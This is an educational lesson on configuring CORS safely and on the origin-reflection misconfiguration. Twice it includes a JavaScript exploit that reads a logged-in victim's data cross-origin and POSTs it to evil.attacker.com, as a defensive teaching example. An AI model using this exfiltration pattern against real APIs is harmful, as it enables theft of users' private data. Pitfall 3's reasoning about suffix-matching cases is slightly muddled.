# Lesson 5 — CORS Without Opening a Hole: The One Line That Exfiltrates Your Data

> **Every CORS header you add is security spent, not gained**: the browser already locked the door; CORS is you choosing to cut keys — and one careless line hands a master key to any stranger who asks.

**Tier:** Intermediate  ·  **Lesson handle:** A full CORS policy for one cross-origin API (allow-list, credentials decision, methods/headers, exact-match validation) plus the one-line misconfig written out with the exploit walkthrough.

---

## Intuition

Picture a hotel with an electronic key-card system. Every guest room door defaults to locked. That is the browser's same-origin policy: it is not a feature you activate, it is the baseline, the factory setting, the world before you do anything. A guest in room 412 cannot open room 413 just by asking. The wall exists automatically.

Now the hotel manager decides that guests in the executive lounge — a separate building across the street — should be able to access the rooftop pool on the main building's top floor. So she cuts key cards that specifically open that one door. The card works only for executive-lounge guests. Only for the rooftop entrance. And she hands them out deliberately, after thinking about it.

That is CORS. Cross-Origin Resource Sharing is the hotel manager cutting specific keys for specific guests to specific doors. Notice what this means: before she cut those keys, the door was already locked. Cutting the keys does not add security. It costs security — a carefully budgeted, deliberate expenditure for a real business reason. Every `Access-Control-Allow-Origin` header you emit is a key you cut. Every `Access-Control-Allow-Credentials: true` is a decision to let those guests bring their own hotel wallet — their cookies, their session tokens, their authenticated identity.

Now imagine a hotel manager who, instead of checking whether the person at the desk is from the executive lounge, just reads the tag on whatever key they hand her and cuts a matching copy. Any guest, from any building in the city, walks up, holds out a key that says "I'm from executive lounge," and walks away with a working rooftop card. That is origin reflection — the catastrophic CORS misconfiguration. The manager confused "the request claims to be from an allowed origin" with "the request is actually from an allowed origin." The browser's preflight check was designed to prevent exactly this, but origin reflection bypasses the entire point.

Keep the hotel mental model. We will build on it throughout the lesson.

---

## What's actually happening

### The same-origin wall as baseline

Before CORS enters the picture at all, understand what the browser does by default when page `https://app.example.com` makes a `fetch()` call to `https://api.other.com/data`.

The browser sends the request. The network delivers the response. But the browser refuses to let the script on `app.example.com` read the response body or headers. The response arrives at the browser's network layer, but a wall sits between that layer and the JavaScript execution context. The script gets an opaque response — a closed envelope. It cannot see inside.

This is not CORS behaving. This is the same-origin policy operating as intended. CORS is the mechanism that, when configured correctly on the server, opens a window in that wall for specific, vetted callers.

Two things are worth repeating until they are reflexive:

1. A missing or restrictive `Access-Control-Allow-Origin` header is not a bug in your server. It is the safe default.
2. Every CORS header you add is a deliberate relaxation of a protection that already existed.

If your API is only ever called by your own frontend (same origin), you do not need CORS headers at all. Not having them is the correct answer.

### The anatomy of a CORS response

When a browser decides to allow a script to read a cross-origin response, the decision rests entirely on a set of response headers the server returns.

**`Access-Control-Allow-Origin`** is the central one. It names which origin may read the response. It takes exactly one of three forms: a specific origin string (`https://app.example.com`), the wildcard `*`, or it can be absent (which means no origin outside the server's own origin may read the response). The browser compares this value against the origin of the page that made the request and either permits or blocks the read. The server does not enforce this — the browser does. A `curl` call or a non-browser client sees the response regardless.

**`Access-Control-Allow-Credentials`** is the escalation switch. When set to `true`, it tells the browser that the response may be read even when the request was made with credentials — cookies, HTTP authentication, TLS client certificates. The spec authors anticipated the danger of combining this with the wildcard, so they made that combination explicitly invalid: a browser will refuse to expose a response when `Access-Control-Allow-Origin: *` and `Access-Control-Allow-Credentials: true` appear together. This is not a convention. It is a hard browser rule.

**`Access-Control-Allow-Methods`** names the HTTP methods a cross-origin caller may use. It appears in preflight responses. Methods not listed here cannot be used cross-origin (for non-simple requests).

**`Access-Control-Allow-Headers`** lists which request headers the cross-origin caller may send. Some headers are always allowed. Others — like `Authorization`, `Content-Type: application/json`, and custom headers — require explicit listing here.

**`Access-Control-Max-Age`** controls how many seconds the browser may cache a preflight result. Longer values reduce round trips. Shorter values are safer during development when your policy is changing.

### The preflight dance

Not every cross-origin request triggers a preflight. The browser distinguishes between "simple" requests and everything else.

A request is considered simple — and proceeds without a preflight — when all of the following hold: the method is `GET`, `HEAD`, or `POST`; the `Content-Type`, if present, is one of `application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain`; no custom headers are set. These criteria exist for historical reasons, because `<form>` submissions and `<img>` tags could always make these kinds of requests cross-origin, so the simple-request path preserves backward compatibility.

The moment your request falls outside those bounds — a `PUT`, a `DELETE`, a `POST` with `Content-Type: application/json`, or any custom header like `Authorization` or `X-Request-ID` — the browser fires a preflight first.

A preflight is an `OPTIONS` request to the same URL, carrying two special request headers:

- `Access-Control-Request-Method`: the method the real request intends to use
- `Access-Control-Request-Headers`: the custom headers the real request intends to send

The server must respond to this `OPTIONS` request with the appropriate `Access-Control-Allow-*` headers before the browser will send the real request. If the server returns a non-permissive preflight response, or returns an error, the real request never fires. The browser simply refuses.

```mermaid
sequenceDiagram
    participant JS as Page script
    participant B as Browser
    participant S as Server

    JS->>B: fetch (PUT / JSON body / custom header)
    B->>S: OPTIONS (preflight)<br/>Access-Control-Request-Method<br/>Access-Control-Request-Headers
    alt Server responds permissively
        S-->>B: 204, Allow-Methods, Allow-Headers, Allow-Origin
        B->>S: Real request (with credentials if allowed)
        S-->>B: Response
        B-->>JS: Response body exposed
    else Server refuses or errors
        S-->>B: Non-permissive or error response
        B-->>JS: Request blocked, real request never sent
    end
```
*The real request only fires once the OPTIONS preflight comes back permissive.*

This is important for security: if you have a mutation endpoint (`POST /api/transfer`) that accepts `application/json`, every browser-based cross-origin attempt will preflight first. An attacker cannot skip the preflight from a browser context. However — and this is critical — simple requests do not preflight. A cross-origin `POST` with `Content-Type: text/plain` sends without preflight. This is the attack surface that the rung 6 lesson on SameSite cookies addresses directly.

### The spectrum from locked to open

CORS configurations form a spectrum, not a binary:

**No CORS headers at all.** The default-safe position. Your server emits nothing. Cross-origin scripts cannot read your responses. Use this whenever your API is not intentionally public or multi-origin.

**`Access-Control-Allow-Origin: *` without credentials.** A genuinely public API — weather data, dictionary lookups, open government datasets — can serve this. It allows any origin to read responses, but because no credentials are sent, the responses must contain nothing sensitive. Any user on any device sees the same data. This is safe for truly public resources.

**`Access-Control-Allow-Origin: *` with credentials — explicitly forbidden.** The spec says no; browsers enforce it. If you see this in the wild, the server will appear to "work" because the browser silently drops the response. Do not attempt to configure this. It is not a useful state.

**Exact allow-list, no credentials.** Your server maintains a list of permitted origins, validates the incoming `Origin` header against it exactly, and if it matches, returns that origin in `Access-Control-Allow-Origin`. No `Access-Control-Allow-Credentials`. This is the right configuration for APIs that serve multiple trusted frontends but carry no per-user data.

**Exact allow-list with credentials.** The most powerful and most dangerous configuration. Used when your API returns user-specific data and your frontend lives on a different origin. Every detail must be deliberate. The allow-list must be airtight. Validation must be exact-match. This is the configuration where the misconfig described below causes real damage.

```mermaid
flowchart TD
    A{"Called cross-origin<br/>by a browser page?"} -->|No| B["No CORS headers<br/>(default-safe)"]
    A -->|Yes| C{"Response contains<br/>per-user data or needs<br/>cookies/Authorization?"}
    C -->|No| D["Access-Control-Allow-Origin: *<br/>no credentials"]
    C -->|Yes| E["Exact allow-list, no wildcard"]
    E --> F{"Origin matches<br/>allow-list exactly?"}
    F -->|Yes| G["Return matched origin +<br/>Allow-Credentials: true"]
    F -->|No| H["Return no Allow-Origin header<br/>(silent block)"]
```
*Wildcard-plus-credentials is never a reachable branch — the spec forbids that combination outright.*

### The catastrophe: origin reflection

Here is the one-line misconfiguration that breaks everything.

A developer needs to support CORS for credentials. They know `*` is forbidden with credentials. So they write code that reads the `Origin` header from the incoming request and copies it, unchanged, into the `Access-Control-Allow-Origin` response header. Their reasoning: "I'll just echo back whatever origin the browser sent, so the browser will be satisfied."

In pseudocode:
```
origin = request.headers["Origin"]
response.headers["Access-Control-Allow-Origin"] = origin
response.headers["Access-Control-Allow-Credentials"] = "true"
```

This is a complete CORS allow-list of size infinity. Any origin on the internet — `https://evil.attacker.com`, `https://phishing.site`, `https://malware.example` — will have its requests permitted and its responses exposed with full credentials.

Now trace the exploit. Alice is logged into `https://bank.example.com`. Her session cookie is stored in the browser. An attacker hosts a page at `https://evil.attacker.com/steal.html`. They social-engineer Alice into visiting it — a phishing link, a forum post, anything. Alice's browser loads `steal.html`. The attacker's script runs:

```javascript
fetch("https://bank.example.com/api/account-summary", {
  credentials: "include"
})
.then(r => r.json())
.then(data => {
  // Send data to attacker's server
  fetch("https://evil.attacker.com/collect", {
    method: "POST",
    body: JSON.stringify(data)
  });
});
```

The browser sends the request. It includes Alice's session cookie — because `credentials: "include"` was specified and the server has declared `Access-Control-Allow-Credentials: true`. The server receives a fully authenticated request, processes it, and returns Alice's account data. The browser receives the response and checks `Access-Control-Allow-Origin`. The server reflected `https://evil.attacker.com` back. The browser sees a match. It hands the response body to the attacker's script. The script exfiltrates Alice's data.

```mermaid
sequenceDiagram
    participant Alice as Alice's browser
    participant Evil as evil.attacker.com
    participant Bank as bank.example.com

    Alice->>Evil: Visits steal.html (phishing link)
    Evil->>Alice: Script runs, fetch with credentials, include
    Alice->>Bank: GET /api/account-summary<br/>Origin, evil.attacker.com, Cookie, session
    Bank-->>Alice: Access-Control-Allow-Origin, evil.attacker.com<br/>Access-Control-Allow-Credentials, true<br/>account data
    Alice->>Alice: Origin header matches, response exposed to script
    Alice->>Evil: POST /collect, Alice's account data
```
*The server reflected the attacker's origin back as if it were on the allow-list, so the browser released the response.*

Alice saw nothing. No prompts. No warnings. She just visited a page.

This is not a theoretical attack. It has appeared in real-world APIs repeatedly. The fix is exactly one word: replace reflection with an allow-list lookup. The incoming `Origin` header is untrusted input. You validate it against a hard-coded list of origins you actually control. If it matches, you return it. If it does not match, you return nothing — not an error, not a rejection header, just no `Access-Control-Allow-Origin` at all, which causes the browser to block the read silently.

### Why the spec forbids wildcard + credentials but reflection still works

This asymmetry confuses developers and is worth naming directly.

The spec authors knew that `*` with credentials was dangerous, so they banned the combination. What they could not ban is a server that dynamically generates a specific-looking origin by copying the request. From the browser's perspective, `Access-Control-Allow-Origin: https://evil.attacker.com` looks like a legitimate explicit allow. The browser has no way to know the server arrived at that value by reflection rather than by consulting an allow-list. The protection against reflection must be implemented by the server, not the browser.

This is a general principle in security: the browser can enforce rules about the response headers it receives. It cannot enforce rules about the server logic that produced them. Server-side validation is the developer's responsibility.

### The null origin trap

One specific variant of the reflection misconfig deserves its own paragraph: allowing the `null` origin.

Certain contexts send `Origin: null`: sandboxed iframes, `file://` pages, redirected requests in some browser configurations. Developers sometimes see `null` in their logs and add it to their allow-list, or write reflection code that passes `null` through. Attackers can trigger `null` origin deliberately using a sandboxed iframe. If your allow-list includes `null`, any attacker who can get their code into a sandboxed iframe on any page Alice visits can make credentialed requests to your API. The rule is simple: never allow the `null` origin.

### Substring and suffix matching failures

Allow-list validation must be exact. Not prefix matching. Not suffix matching. Not substring containment. Exact equality after normalization.

Consider an allow-list check written as:
```
if (origin.endsWith("example.com")) { allow }
```

An attacker registers `evil-example.com` and hosts their steal page there. The `Origin` header is `https://evil-example.com`. It ends with `example.com`. The check passes. The attack succeeds.

Or consider a check that looks for `example.com` as a substring: `https://notexample.com.evil.com` contains the string `example.com`. A naively written substring check would pass it.

The correct check is: trim, lowercase-normalize, and compare the full origin string against each element of the allow-list with strict equality. No substring. No regex with unanchored patterns. Exact match.

---

## The workflow (copy this)

Use this sequence every time you need to add CORS to an endpoint.

**Step 1: Decide if CORS is actually needed.**
Ask: will this endpoint ever be called by a browser-based page on a different origin? If the answer is no — it is an internal API, it is server-to-server only, it is accessed through a same-origin proxy — add nothing. Stop here. No CORS headers means maximum protection.

**Step 2: Decide whether credentials are required.**
Ask: does the response contain per-user data, or does the request need to carry a session cookie or `Authorization` header? If yes, you need credentialed CORS and must follow the strict allow-list path. If no — the response is the same for every caller, no auth needed — you can use `*` and avoid all the complexity of allow-list management.

**Step 3: Define the allow-list.**
Write down, explicitly, every origin that should have access. This is a code-review-worthy artifact. Typical entries: your production frontend origin, your staging frontend origin (consider whether this is wise), and nothing else. Do not include development origins in production configuration unless you have a deployment-time injection strategy.

**Step 4: Implement exact-match validation.**
In whatever language or framework you use, write a function that takes the incoming `Origin` header and returns a boolean. The function does: normalize the input (lowercase, trim whitespace), iterate the allow-list, compare with strict equality, return true only on an exact hit, return false on no match. No regex. No substring. No `endsWith`.

**Step 5: Set the response headers conditionally.**
If validation passes: emit `Access-Control-Allow-Origin` with the (validated, matched) origin value. Emit `Vary: Origin` so that caches downstream do not serve one origin's response to a different origin. Emit `Access-Control-Allow-Credentials: true` only if you decided in Step 2 that credentials are required.

**Step 6: Handle preflight.**
For `OPTIONS` requests on the same paths, respond with `Access-Control-Allow-Methods` (list only methods the endpoint actually supports), `Access-Control-Allow-Headers` (list only headers you actually consume — not a kitchen-sink catch-all), and `Access-Control-Max-Age` (a reasonable cache duration; something in the range of a few hundred to a few thousand seconds is common, but verify against your framework's guidance). Return a `204 No Content` status.

**Step 7: Write a test for the misconfig.**
Add an automated test that sends a request with `Origin: https://evil.attacker.com` and asserts that the response does NOT contain `Access-Control-Allow-Origin: https://evil.attacker.com`. This test will catch any regression to origin reflection. Add a second test that confirms the `null` origin is also rejected.

**Step 8: Add a `Vary: Origin` header.**
Everywhere you conditionally set `Access-Control-Allow-Origin` based on the request origin, you must also emit `Vary: Origin`. Without it, a shared cache (CDN, reverse proxy) might serve a cached response that contains `Access-Control-Allow-Origin: https://app.example.com` to a request from a different origin, causing that origin to gain access it should not have — or, conversely, blocking an origin that should have access. `Vary: Origin` tells caches to key separately on the `Origin` request header.

---

## Produce the artifact

The artifact for this lesson is two things in one document: a CORS policy specification for a real endpoint, and the one-line misconfig written out alongside its exploit trace. Both go into your code's documentation or your team's security runbook.

```
==============================================================
CORS POLICY — /api/user/profile  (example endpoint)
==============================================================

INTENT
  This endpoint returns per-user profile data. It is called by
  the frontend SPA hosted on a separate origin. Credentials
  (session cookie) are required.

ALLOW-LIST
  Permitted origins (exact match, case-sensitive after lowercase normalization):
    https://app.example.com
    https://staging.example.com

  NOT permitted:
    * (wildcard)
    null
    Any origin not explicitly listed above

CREDENTIALS
  Access-Control-Allow-Credentials: true
  Required because the session cookie must ride along.

METHODS
  Access-Control-Allow-Methods: GET, OPTIONS
  (This endpoint is read-only. POST/PUT/DELETE are not supported
   cross-origin and are not listed.)

HEADERS
  Access-Control-Allow-Headers: Authorization, Content-Type
  (Only headers this endpoint actually consumes. Not a wildcard.)

MAX-AGE
  Access-Control-Max-Age: 600
  (Preflight result cached for 10 minutes.)

VARY
  Vary: Origin
  (Required on all responses where Allow-Origin is conditionally set.)

VALIDATION PSEUDOCODE
  ALLOWED = {"https://app.example.com", "https://staging.example.com"}

  function cors_allow_origin(request_origin):
    normalized = request_origin.strip().lower()
    if normalized in ALLOWED:
      return normalized   // return the matched value, not the input
    return null           // emit no Allow-Origin header

  Note: return the value from the allow-list, not the input.
  This prevents any injection via case manipulation.

==============================================================
THE MISCONFIG — origin reflection
==============================================================

BROKEN CODE (do not use):
  response["Access-Control-Allow-Origin"] = request["Origin"]
  response["Access-Control-Allow-Credentials"] = "true"

WHAT THIS DOES:
  Grants every origin on the internet credentialed read access
  to every response from this endpoint.

EXPLOIT WALKTHROUGH:
  1. Alice is logged into https://app.example.com.
     Her session cookie is live in the browser.

  2. Attacker hosts https://evil.attacker.com/steal.html:

     fetch("https://api.example.com/api/user/profile", {
       credentials: "include"
     })
     .then(r => r.json())
     .then(d => fetch("https://evil.attacker.com/collect",
                      { method: "POST", body: JSON.stringify(d) }));

  3. Alice visits steal.html (phishing link, forum post, etc.).

  4. Browser sends request to /api/user/profile.
     - Origin: https://evil.attacker.com
     - Cookie: <Alice's session>

  5. Server reflects: Access-Control-Allow-Origin: https://evil.attacker.com
     Server emits:   Access-Control-Allow-Credentials: true

  6. Browser sees matching Allow-Origin. Exposes response to script.

  7. Attacker receives Alice's profile data. Alice sees nothing.

ROOT CAUSE:
  Trusted the Origin header as a capability rather than
  validating it against an explicit allow-list.

FIX (one line change):
  Replace reflection with allow-list lookup.
  Return null (emit no header) on any non-matching origin.
==============================================================
```

---

## Pitfalls

**Pitfall 1: Silencing CORS errors by reflecting the origin**
The tell: a developer sees a CORS error in the browser console, investigates, finds that reflecting the `Origin` header "fixes" it, and ships that code. The fix appears to work because the browser stops complaining. The actual result is that any origin on the internet now has credentialed access.
Fix: treat a CORS browser error as a signal to implement an allow-list correctly, not as a noise to suppress. Write the allow-list, validate by exact match, and add the regression test from Step 7 of the workflow.

**Pitfall 2: Assuming wildcard + credentials is blocked and therefore safe to attempt**
The tell: a developer believes that since browsers reject `Access-Control-Allow-Origin: *` with `Access-Control-Allow-Credentials: true`, this combination is "safe to try" in the code because it will just be ignored. The risk is that the code path that sets `*` and `true` together might be inconsistent across environments, or that a future refactor separates them in a way that makes one work while the other regresses — and the assumption of "always both present" breaks.
Fix: never write code that sets both. Choose one or the other. If credentials are needed, use the allow-list path. If wildcard is appropriate, remove the credentials header entirely.

**Pitfall 3: Substring or suffix origin matching**
The tell: the allow-list check uses `origin.includes("example.com")` or `origin.endsWith(".example.com")`. Works for legitimate origins. Also works for `https://notexample.com` (endsWith fails here but includes passes) or `https://evil.example.com.attacker.com` (endsWith might pass depending on implementation).
Fix: exact equality only. Normalize both strings to lowercase. Compare the full origin string. If you want to allow a wildcard subdomain pattern, enumerate the actual subdomains you need and add each explicitly, or write a specific suffix check that anchors on the scheme and verifies the full host structure.

**Pitfall 4: Allowing the null origin**
The tell: the allow-list includes the string `"null"` because someone saw `Origin: null` in logs and added it without understanding the source. Or the validation code has a special case: `if origin == null { allow }`.
Fix: remove `null` from all allow-lists. Audit the code for any null-handling that grants CORS permissions. The `null` origin is not a real origin you should be trusting; it is a signal that the request came from an unusual context that warrants more investigation, not automatic allowance.

**Pitfall 5: Setting CORS headers on endpoints that do not need them**
The tell: a developer adds CORS headers globally to all responses as a "convenience," including on internal admin APIs, authentication endpoints, and any route that could not plausibly need cross-origin access from another site.
Fix: CORS headers are opt-in, per-resource or per-route. Apply them only to endpoints that have a documented, reviewed business need for cross-origin access. An internal admin API having `Access-Control-Allow-Origin: *` is unnecessary attack surface even if today no one is exploiting it.

**Pitfall 6: Over-broad Allow-Headers**
The tell: the preflight response contains `Access-Control-Allow-Headers: *` or a long list of every HTTP header imaginable copied from a Stack Overflow answer. This means the server has declared it will accept and process any header a cross-origin caller sends, including custom headers the server code does not actually use.
Fix: enumerate only the headers your endpoint actually reads and acts on. If the endpoint checks `Authorization` and `Content-Type`, list those two. Nothing else. This limits the surface area for header-injection style attacks and keeps the policy honest.

---

## Terms used

- **CORS (Cross-Origin Resource Sharing):** The mechanism by which a server deliberately grants specific other origins permission to read its responses, relaxing the same-origin policy. It is not a security feature — it is a controlled relaxation of one.

- **Same-origin policy:** The browser's default rule that script on one origin may not freely read responses from another origin. The wall that exists before any CORS configuration.

- **Origin:** The triple of scheme, host, and port. Two URLs share an origin only if all three match exactly. `https://app.example.com` and `https://api.example.com` are different origins even though they share a domain.

- **Cross-origin:** A request or access between two different origins.

- **Access-Control-Allow-Origin:** The CORS response header naming which origin (or wildcard `*`) may read the response. The browser checks this before exposing a cross-origin response to JavaScript.

- **Access-Control-Allow-Credentials:** The CORS header that, when `true`, permits cookies and auth tokens to ride along on cross-origin requests. Explicitly forbidden by the spec in combination with the `*` wildcard.

- **Access-Control-Allow-Methods / Allow-Headers / Max-Age:** CORS headers controlling which HTTP methods and request headers are permitted cross-origin, and how long a preflight result may be cached.

- **Preflight:** A browser-sent `OPTIONS` request carrying `Access-Control-Request-Method` and `Access-Control-Request-Headers` that checks permission before a non-simple cross-origin request proceeds. The server must respond permissively before the real request fires.

- **Simple request:** A cross-origin request that meets criteria (specific methods, specific content types, no custom headers) that allow it to skip the preflight. Does not mean it is safe — simple requests still send cookies.

- **Origin reflection:** The dangerous CORS misconfiguration of echoing the incoming `Origin` request header directly into `Access-Control-Allow-Origin`, combined with `Access-Control-Allow-Credentials: true`. Grants every origin on the internet credentialed read access.

- **Allow-list:** A set of explicitly permitted values matched exactly against untrusted input. The correct implementation strategy for CORS origin validation.

- **Opaque response:** A cross-origin response the browser receives but will not let the page's script read. The default state when no CORS headers permit the read.

- **Browser-enforced:** A control the server asks for via response headers that a cooperating modern browser applies. Non-browser clients (curl, server-to-server) are unaffected by CORS headers.

- **Vary: Origin:** A response header telling caches to key their stored responses on the `Origin` request header, preventing one origin's permitted response from being served to a different origin.

- **`null` origin:** A special origin value sent by sandboxed iframes, `file://` pages, and certain redirect chains. Should never appear in a CORS allow-list because attackers can trigger it deliberately.

---

## Going deeper

**Read:** The Fetch specification's CORS section is the authoritative source on exactly what "simple request" means and the precise algorithm browsers use to evaluate preflight responses. Read it once — it is dense but not long, and it removes all ambiguity about edge cases.

**Practice:** Take any API you own that currently has CORS configured. Audit it against the workflow above. Write the misconfig regression test (Step 7). Run it. If it passes today, commit it — it will catch the next refactor that accidentally introduces reflection.

**Practice:** Look for the `Vary: Origin` header in your API responses using the network tab. If you conditionally set `Access-Control-Allow-Origin` but `Vary: Origin` is absent, you have a cache-poisoning risk. Add it.

**Inspect real behavior:** Open a browser dev tools network tab. Find a cross-origin fetch on any modern web app. Look at the preflight `OPTIONS` request and its response. Then look at the real request that follows. Trace the headers. See the mechanism operating live before reading about it further.

**Bridge to Rung 6 — SameSite Cookies and CSRF:** Everything in this lesson assumed that the attacker is trying to read cross-origin responses (exfiltration). But there is a companion threat: causing the victim's browser to send a state-changing request the user never intended — a funds transfer, a password change, a data deletion — exploiting the fact that cookies ride along automatically on requests to their destination domain. CORS does not prevent this. An attacker can cause a `POST` with `Content-Type: text/plain` (a simple request that skips preflight) to fire with full cookies attached, and your server acts on it without ever reading the response. The fix is not more CORS. It is the `SameSite` cookie attribute, which controls whether cookies travel on cross-site requests at all. That is the entire subject of rung 6: treating the cookie as the weapon, not just the credential, and disarming it at the source.
